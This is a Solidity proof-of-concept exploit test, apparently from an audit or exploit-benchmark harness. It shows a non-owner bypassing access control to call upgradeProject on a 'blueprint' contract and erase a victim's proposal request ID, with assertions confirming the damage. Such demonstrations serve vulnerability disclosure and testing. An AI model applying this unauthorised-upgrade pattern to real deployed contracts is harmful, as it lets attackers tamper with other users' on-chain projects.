// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        bytes32 pid = keccak256("victim-project-l07");
        _setupVictim(victim, pid);

        // Attacker discovers the victim's project ID without privileged data.
        bytes32 discovered = blueprint.getLatestUserProjectID(victim);
        assertEq(discovered, pid, "project not discoverable");

        // Confirm the project exists and has a proposal request.
        (, bytes32 propBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(propBefore != bytes32(0), "no proposal request");

        // Attacker resets the victim's project state.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Harmful outcome: proposal request ID is erased.
        (, bytes32 propAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal request not reset");
    }

    function _setupVictim(address victim, bytes32 pid) private {
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");
    }
}
